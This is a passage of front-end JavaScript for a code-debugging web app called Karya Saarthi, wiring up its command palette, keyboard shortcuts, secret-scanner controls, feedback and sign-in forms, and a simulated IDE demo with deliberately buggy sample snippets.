    showToast(`Saved saarthi-fixed.${ext}`);
  });

  els.analyzeBtn.addEventListener('click', () => void runCodeAnalysis());

  els.copyCodeBtn.addEventListener('click', async () => {
    if (!state.lastFixedCode) return;
    try {
      await navigator.clipboard.writeText(state.lastFixedCode);
      const prev = els.copyCodeBtn.textContent;
      els.copyCodeBtn.textContent = 'Copied ✓';
      setTimeout(() => {
        els.copyCodeBtn.textContent = prev;
      }, 1500);
      showToast('Fixed code copied to clipboard');
    } catch {
      showToast('Copy unavailable in this browser context');
    }
  });

  els.applyCodeBtn.addEventListener('click', () => {
    if (!state.lastFixedCode) return;
    state.preApplyCode = els.codeInput.value;
    els.codeInput.value = state.lastFixedCode;
    els.undoFixBtn?.classList.remove('is-hidden');
    renderRealtimeDiagnostics();
    showToast('Applied corrected code — click Undo Fix to revert');
  });

  if (els.undoFixBtn) {
    els.undoFixBtn.addEventListener('click', () => {
      if (!state.preApplyCode) return;
      els.codeInput.value = state.preApplyCode;
      state.preApplyCode = '';
      els.undoFixBtn.classList.add('is-hidden');
      renderRealtimeDiagnostics();
      showToast('Reverted editor to previous code');
    });
  }

  els.clearHistoryBtn.addEventListener('click', () => {
    state.history = [];
    renderHistory();
  });

  if (els.secretScanInput) {
    els.secretScanInput.addEventListener('input', runOfflineSecretScanner);
  }
  els.scannerSampleBtns.forEach((btn) => {
    btn.addEventListener('click', () => {
      const key = btn.dataset.scanPreset;
      if (key in SCANNER_PRESETS && els.secretScanInput) {
        els.secretScanInput.value = SCANNER_PRESETS[key];
        runOfflineSecretScanner();
      }
    });
  });
  if (els.copyRedactedBtn) {
    els.copyRedactedBtn.addEventListener('click', async () => {
      try {
        await navigator.clipboard.writeText(els.secretScanOutput.textContent || '');
        const prev = els.copyRedactedBtn.textContent;
        els.copyRedactedBtn.textContent = 'Copied ✓';
        setTimeout(() => {
          els.copyRedactedBtn.textContent = prev;
        }, 1500);
        showToast('Redacted output copied to clipboard');
      } catch {
        showToast('Copy unavailable');
      }
    });
  }
  els.copyCmdBtns.forEach((btn) => {
    btn.addEventListener('click', async () => {
      try {
        await navigator.clipboard.writeText(btn.dataset.copyCmd || '');
        const prev = btn.textContent;
        btn.textContent = 'Copied ✓';
        setTimeout(() => {
          btn.textContent = prev;
        }, 1500);
        showToast('Command copied to clipboard');
      } catch {
        showToast('Copy unavailable');
      }
    });
  });

  els.openAuthBtn.addEventListener('click', () => openAuthModal('signup'));
  els.quotaSigninBtn.addEventListener('click', () => openAuthModal('signup'));
  els.closeAuthBtn.addEventListener('click', closeAuthModal);
  els.authBackdrop.addEventListener('click', (e) => {
    if (e.target === els.authBackdrop) closeAuthModal();
  });

  if (els.openShortcutsBtn && els.shortcutsBackdrop) {
    els.openShortcutsBtn.addEventListener('click', () => {
      els.shortcutsBackdrop.classList.remove('is-hidden');
    });
    els.closeShortcutsBtn.addEventListener('click', () => {
      els.shortcutsBackdrop.classList.add('is-hidden');
    });
    els.shortcutsBackdrop.addEventListener('click', (e) => {
      if (e.target === els.shortcutsBackdrop) els.shortcutsBackdrop.classList.add('is-hidden');
    });
  }

  // Command Palette (Ctrl+K)
  const THEME_SWATCH_CLASS = {
    'saarthi-navy': 'swatch-navy',
    'karya-daylight': 'swatch-daylight',
    'saffron-indigo': 'swatch-saffron',
    'emerald-nocturne': 'swatch-emerald',
    'arctic-frost': 'swatch-arctic',
    'sunset-copper': 'swatch-copper',
    'nordic-slate': 'swatch-nordic',
    'warm-parchment': 'swatch-parchment',
  };

  function buildCommandItems() {
    const items = [
      { group: 'Actions', title: 'Run Explain & Fix', tag: 'Ctrl+Enter', run: () => { switchView('studio'); void runCodeAnalysis(); } },
      { group: 'Actions', title: 'Run JS Sandbox Console', tag: 'Ctrl+Shift+R', run: () => { switchView('studio'); runJsSandbox(); } },
      { group: 'Actions', title: 'Run Code Optimiser', tag: 'Ctrl+Shift+O', run: () => { switchView('studio'); setMode('optimize'); void runCodeAnalysis(); } },
      { group: 'Actions', title: 'New Scratchpad Tab', tag: 'Editor', run: () => { switchView('studio'); createNewTab(); } },
      { group: 'Actions', title: 'Toggle Focus Mode (Full Width)', tag: 'Ctrl+Shift+F', run: () => toggleFocusMode() },
      { group: 'Actions', title: 'Open Local Code File', tag: 'Upload', run: () => { switchView('studio'); els.openFileBtn?.click(); } },
      { group: 'Actions', title: 'Inspect JWT Token Offline', tag: 'Security', run: () => { switchView('tools'); els.jwtInput?.focus(); } },
      { group: 'Actions', title: 'Open Regex Tester', tag: 'Security', run: () => { switchView('tools'); els.regexPatternInput?.focus(); } },
      { group: 'Actions', title: 'Toggle Frosted Glass Surface', tag: state.surface === 'glass' ? 'Glass → Crisp' : 'Crisp → Glass', run: () => applySurface(state.surface === 'glass' ? 'crisp' : 'glass', true) },
      { group: 'Actions', title: 'Format Editor Code', tag: 'Utility', run: () => els.formatCodeBtn?.click() },
      { group: 'Actions', title: 'Copy Shareable Snippet Link', tag: 'Share', run: () => void shareCurrentSnippet() },
      { group: 'Actions', title: 'Export AI Debug Report (.md)', tag: 'Markdown', run: () => els.exportReportBtn?.click() },
      { group: 'Actions', title: 'Sign in with Karya Saarthi', tag: 'Unlimited', run: () => openAuthModal('signup') },
      { group: 'Actions', title: 'Send Developer Feedback', tag: 'Feedback', run: () => els.openFeedbackBtn?.click() },
      { group: 'Views', title: 'IDE Studio Workbench', tag: 'View', run: () => switchView('studio') },
      { group: 'Views', title: 'Security Secret Scanner & Deploy Hub', tag: 'View', run: () => switchView('tools') },
      { group: 'Views', title: 'Firebase Firestore & Karya Saarthi CRM', tag: 'View', run: () => switchView('firebase') },
      { group: 'Views', title: 'VS Code & Chrome Extension Previews', tag: 'View', run: () => switchView('extensions') },
    ];

    THEME_ORDER.forEach((key) => {
      items.push({
        group: 'Brand Themes',
        title: THEME_LABELS[key],
        tag: state.theme === key ? 'Active' : 'Theme',
        swatch: THEME_SWATCH_CLASS[key],
        run: () => applyTheme(key, true),
      });
    });

    Object.entries(BG_LABELS).forEach(([key, label]) => {
      items.push({
        group: 'Canvas Backgrounds',
        title: label,
        tag: state.bg === key ? 'Active' : 'Background',
        run: () => applyBackground(key, true),
      });
    });

    PRESET_KEYS.forEach((key) => {
      const opt = els.presetSelect?.querySelector(`option[value="${key}"]`);
      items.push({
        group: 'Code Samples',
        title: opt ? opt.textContent : PRESET_FILENAMES[key],
        tag: PRESET_FILENAMES[key],
        run: () => {
          switchView('studio');
          loadPreset(key);
          showToast(`Loaded ${PRESET_FILENAMES[key]}`);
        },
      });
    });

    return items;
  }

  let cmdFiltered = [];
  let cmdActiveIdx = 0;

  function renderCommandList(query = '') {
    if (!els.cmdResultsList) return;
    const q = query.trim().toLowerCase();
    const all = buildCommandItems();
    cmdFiltered = q
      ? all.filter((item) => `${item.group} ${item.title} ${item.tag}`.toLowerCase().includes(q))
      : all;
    cmdActiveIdx = 0;

    els.cmdResultsList.replaceChildren();
    if (els.cmdCountLabel) {
      els.cmdCountLabel.textContent = `${cmdFiltered.length} command${cmdFiltered.length === 1 ? '' : 's'}`;
    }

    if (cmdFiltered.length === 0) {
      const empty = document.createElement('div');
      empty.className = 'cmd-empty';
      empty.textContent = `No matching commands for "${query}"`;
      els.cmdResultsList.appendChild(empty);
      return;
    }

    let lastGroup = '';
    cmdFiltered.forEach((item, idx) => {
      if (item.group !== lastGroup) {
        lastGroup = item.group;
        const lbl = document.createElement('div');
        lbl.className = 'cmd-group-label';
        lbl.textContent = item.group;
        els.cmdResultsList.appendChild(lbl);
      }
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = `cmd-item${idx === 0 ? ' is-selected' : ''}`;
      btn.dataset.cmdIndex = String(idx);
      btn.setAttribute('role', 'option');
      btn.setAttribute('aria-selected', String(idx === 0));

      const main = document.createElement('span');
      main.className = 'cmd-item-main';
      if (item.swatch) {
        const sw = document.createElement('span');
        sw.className = `swatch-chip ${item.swatch}`;
        main.appendChild(sw);
      }
      const title = document.createElement('span');
      title.className = 'cmd-item-title';
      title.textContent = item.title;
      main.appendChild(title);

      const tag = document.createElement('span');
      tag.className = 'cmd-item-tag';
      tag.textContent = item.tag;

      btn.append(main, tag);
      btn.addEventListener('click', () => executeCommand(idx));
      btn.addEventListener('mouseenter', () => setCommandSelection(idx));
      els.cmdResultsList.appendChild(btn);
    });
  }

  function setCommandSelection(idx) {
    if (!cmdFiltered.length || !els.cmdResultsList) return;
    cmdActiveIdx = (idx + cmdFiltered.length) % cmdFiltered.length;
    const buttons = els.cmdResultsList.querySelectorAll('.cmd-item');
    buttons.forEach((b, i) => {
      const selected = i === cmdActiveIdx;
      b.classList.toggle('is-selected', selected);
      b.setAttribute('aria-selected', String(selected));
      if (selected) b.scrollIntoView({ block: 'nearest' });
    });
  }

  function openCommandPalette() {
    if (!els.cmdBackdrop || !els.cmdInput) return;
    setAppearanceOpen(false);
    els.cmdBackdrop.classList.remove('is-hidden');
    els.cmdInput.value = '';
    renderCommandList('');
    els.cmdInput.focus();
  }

  function closeCommandPalette() {
    els.cmdBackdrop?.classList.add('is-hidden');
  }

  function executeCommand(idx) {
    const item = cmdFiltered[idx];
    if (!item) return;
    closeCommandPalette();
    item.run();
  }

  if (els.openCmdBtn) els.openCmdBtn.addEventListener('click', openCommandPalette);
  if (els.footerCmdBtn) els.footerCmdBtn.addEventListener('click', openCommandPalette);
  if (els.footerThemeBtn) {
    els.footerThemeBtn.addEventListener('click', () => {
      setAppearanceOpen(true);
      window.scrollTo({ top: 0, behavior: 'smooth' });
    });
  }
  if (els.cmdBackdrop) {
    els.cmdBackdrop.addEventListener('click', (e) => {
      if (e.target === els.cmdBackdrop) closeCommandPalette();
    });
  }
  if (els.cmdInput) {
    els.cmdInput.addEventListener('input', () => renderCommandList(els.cmdInput.value));
    els.cmdInput.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowDown') {
        e.preventDefault();
        setCommandSelection(cmdActiveIdx + 1);
      } else if (e.key === 'ArrowUp') {
        e.preventDefault();
        setCommandSelection(cmdActiveIdx - 1);
      } else if (e.key === 'Enter') {
        e.preventDefault();
        executeCommand(cmdActiveIdx);
      }
    });
  }

  async function checkApiHealth() {
    if (!els.apiHealthDot || !els.apiHealthText) return;
    const t0 = performance.now();
    try {
      const res = await fetch('/api/health', { cache: 'no-store' });
      const ms = Math.max(1, Math.round(performance.now() - t0));
      if (res.ok) {
        els.apiHealthDot.className = 'health-dot is-online';
        els.apiHealthText.textContent = `API Online · ${ms} ms`;
      } else {
        els.apiHealthDot.className = 'health-dot is-offline';
        els.apiHealthText.textContent = `API HTTP ${res.status}`;
      }
    } catch {
      els.apiHealthDot.className = 'health-dot is-offline';
      els.apiHealthText.textContent = 'API Offline';
    }
  }

  // Global keyboard shortcuts
  document.addEventListener('keydown', (e) => {
    const inField = ['INPUT', 'TEXTAREA', 'SELECT'].includes(document.activeElement?.tagName || '');
    if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'k') {
      e.preventDefault();
      if (els.cmdBackdrop?.classList.contains('is-hidden')) openCommandPalette();
      else closeCommandPalette();
    } else if ((e.ctrlKey || e.metaKey) && e.key === 'Enter') {
      e.preventDefault();
      void runCodeAnalysis();
    } else if ((e.ctrlKey || e.metaKey) && e.shiftKey && e.key.toLowerCase() === 't') {
      e.preventDefault();
      cycleTheme();
    } else if ((e.ctrlKey || e.metaKey) && e.shiftKey && e.key.toLowerCase() === 'r') {
      e.preventDefault();
      switchView('studio');
      runJsSandbox();
    } else if ((e.ctrlKey || e.metaKey) && e.shiftKey && e.key.toLowerCase() === 'f') {
      e.preventDefault();
      toggleFocusMode();
    } else if ((e.ctrlKey || e.metaKey) && e.shiftKey && e.key.toLowerCase() === 'o') {
      e.preventDefault();
      setMode('optimize');
      void runCodeAnalysis();
    } else if (!inField && e.key === '?') {
      e.preventDefault();
      els.shortcutsBackdrop?.classList.remove('is-hidden');
    } else if (e.key === 'Escape') {
      setAppearanceOpen(false);
      closeCommandPalette();
      if (!els.authBackdrop.classList.contains('is-hidden')) closeAuthModal();
      if (els.feedbackBackdrop && !els.feedbackBackdrop.classList.contains('is-hidden')) {
        els.feedbackBackdrop.classList.add('is-hidden');
      }
      if (els.shortcutsBackdrop && !els.shortcutsBackdrop.classList.contains('is-hidden')) {
        els.shortcutsBackdrop.classList.add('is-hidden');
      }
    }
  });

  if (els.openFeedbackBtn && els.feedbackBackdrop) {
    els.openFeedbackBtn.addEventListener('click', () => {
      els.feedbackError.classList.add('is-hidden');
      els.feedbackBackdrop.classList.remove('is-hidden');
      document.getElementById('feedback-message')?.focus();
    });
    els.closeFeedbackBtn.addEventListener('click', () => {
      els.feedbackBackdrop.classList.add('is-hidden');
    });
    els.feedbackBackdrop.addEventListener('click', (e) => {
      if (e.target === els.feedbackBackdrop) els.feedbackBackdrop.classList.add('is-hidden');
    });
    els.feedbackForm.addEventListener('submit', async (event) => {
      event.preventDefault();
      els.feedbackError.classList.add('is-hidden');
      const fd = new FormData(els.feedbackForm);
      try {
        const headers = { 'Content-Type': 'application/json' };
        if (state.token) headers.Authorization = `Bearer ${state.token}`;
        const res = await fetch('/api/feedback', {
          method: 'POST',
          headers,
          body: JSON.stringify({
            rating: Number(fd.get('rating') || 5),
            category: String(fd.get('category') || 'accuracy'),
            message: String(fd.get('message') || '').trim(),
            platform: 'web',
          }),
        });
        const data = await res.json();
        if (!res.ok) {
          els.feedbackError.textContent = data.error?.message || 'Unable to submit feedback.';
          els.feedbackError.classList.remove('is-hidden');
          return;
        }
        els.feedbackForm.reset();
        els.feedbackBackdrop.classList.add('is-hidden');
        showToast('Feedback submitted — thank you!');
        void loadDashboardOverview();
      } catch {
        els.feedbackError.textContent = 'Network error sending feedback.';
        els.feedbackError.classList.remove('is-hidden');
      }
    });
  }

  els.modalTabs.forEach((btn) => {
    btn.addEventListener('click', () => switchAuthTab(btn.dataset.authTab));
  });

  els.signupForm.addEventListener('submit', (e) => void handleSignupSubmit(e));
  els.loginForm.addEventListener('submit', (e) => void handleLoginSubmit(e));

  els.signOutBtn.addEventListener('click', () => {
    state.token = '';
    state.user = null;
    localStorage.removeItem('saarthi_jwt');
    localStorage.removeItem('saarthi_user');
    updateAuthUI();
    showToast('Signed out of Karya Saarthi');
  });

  els.refreshDashboardBtn.addEventListener('click', () => void loadDashboardOverview());

  els.vscodeDemoTrigger.addEventListener('click', () => {
    switchView('studio');
    loadPreset('js-offbyone');
    void runCodeAnalysis();
  });

  if (els.vscodeOptTrigger) {
    els.vscodeOptTrigger.addEventListener('click', () => {
      switchView('studio');
      loadPreset('js-optimizer');
      void runCodeAnalysis();
    });
  }

  const SIM_IDES = {
    github: {
      url: 'https://github.dev/karyasaarthi/demo/checkout.js',
      domLabel: 'Monaco DOM',
      language: 'javascript',
      filename: 'checkout.js',
      error: 'NaN returned for cart total',
      bugLine: 3,
      lines: [
        'function totalCart(prices) {',
        '  let sum = 0;',
        '  for (let i = 0; i <= prices.length; i++) sum += prices[i];',
        '  return sum;',
        '}',
      ],
    },
    replit: {
      url: 'https://replit.com/@karyasaarthi/cart-py/main.py',
      domLabel: 'CodeMirror 6',
      language: 'python',
      filename: 'main.py',
      error: 'Mutable default list shared across calls',
      bugLine: 1,
      lines: [
        'def add_to_cart(item, bucket=[]):',
        '    bucket.append(item)',
        '    return bucket',
        '',
        'print(add_to_cart("laptop"))',
      ],
    },
  };
  let activeSimIde = 'github';

  function renderSimulatedIde(key) {
    const cfg = SIM_IDES[key];
    if (!cfg || !els.simEditorLines) return;
    activeSimIde = key;
    if (els.simUrlLabel) els.simUrlLabel.textContent = cfg.url;
    if (els.simDomLabel) els.simDomLabel.textContent = cfg.domLabel;
    els.simIdeBtns.forEach((b) => b.classList.toggle('is-active', b.dataset.simIde === key));
    els.chromeOverlayPopup.classList.add('is-hidden');
    els.simEditorLines.replaceChildren();
    cfg.lines.forEach((text, i) => {
      const row = document.createElement('div');
      row.className = `sim-line${i + 1 === cfg.bugLine ? ' is-buggy' : ''}`;
      const ln = document.createElement('span');
      ln.className = 'sim-ln';
      ln.textContent = String(i + 1);
      const codeSpan = document.createElement('span');
      codeSpan.className = 'view-line';
      codeSpan.textContent = text;
      row.append(ln, codeSpan);
      els.simEditorLines.appendChild(row);
    });
  }

  els.simIdeBtns.forEach((btn) => {
    btn.addEventListener('click', () => renderSimulatedIde(btn.dataset.simIde));
  });

  els.chromeAskBtn.addEventListener('click', async () => {
    const cfg = SIM_IDES[activeSimIde];
    const lines = Array.from(document.querySelectorAll('#simulated-monaco-lines .view-line'))
      .map((el) => el.textContent)
      .join('\n');

    els.chromeOverlayPopup.classList.remove('is-hidden');
    els.chromeOverlayExplanation.textContent = `Scraping ${cfg.domLabel} and calling /api/code/analyze...`;
    els.chromeOverlayCode.textContent = '';

    const headers = {
      'Content-Type': 'application/json',
      'X-Client-Id': state.clientId,
    };
    if (state.token) headers.Authorization = `Bearer ${state.token}`;

    try {
      const res = await fetch('/api/code/analyze', {
        method: 'POST',
        headers,
        body: JSON.stringify({
          code: lines,
          errorMessage: cfg.error,
          language: cfg.language,
          mode: 'debug',
          filename: cfg.filename,
        }),
      });
      const data = await res.json();
      if (res.status === 429) {
        els.chromeOverlayExplanation.textContent =
          data.error?.message || 'Daily free limit reached. Sign in with Karya Saarthi.';
        openAuthModal('signup');
        return;
      }
      if (typeof data.meta?.remainingFreeRequests === 'number') {
        state.remainingFree = data.meta.remainingFreeRequests;
        updateAuthUI();
      }
      els.chromeOverlayExplanation.textContent = data.explanation;
      els.chromeOverlayCode.textContent = data.fixed_code;
    } catch {
      els.chromeOverlayExplanation.textContent = 'Failed to reach localhost backend API.';
    }
  });

  els.chromeOverlayClose.addEventListener('click', () => {
    els.chromeOverlayPopup.classList.add('is-hidden');
  });

  // Boot studio
  applyTheme(state.theme, false);
  applyBackground(state.bg, false);
  applySurface(state.surface, false);
  applyFontSize(state.editorFontSize, false);
  if (!tryLoadSharedSnippetFromHash()) {
    loadPreset('js-offbyone');
    initEditorTabs();
  } else {
    editorTabs = [
      {
        id: 'tab-shared',
        name: `shared.${getFileExtension(els.languageSelect.value)}`,
        language: els.languageSelect.value,
        mode: state.mode,
        error: els.errorInput.value,
        code: els.codeInput.value,
      },
    ];
    activeTabId = 'tab-shared';
    renderTabs();
  }
  if (localStorage.getItem('saarthi_focus_mode') === '1') {
    document.body.classList.add('is-focus-mode');
    els.focusModeBtn?.setAttribute('aria-pressed', 'true');
  }
  runOfflineSecretScanner();
  runRegexTester();
  updateAuthUI();
  void loadDashboardOverview();
  void checkApiHealth();
})();
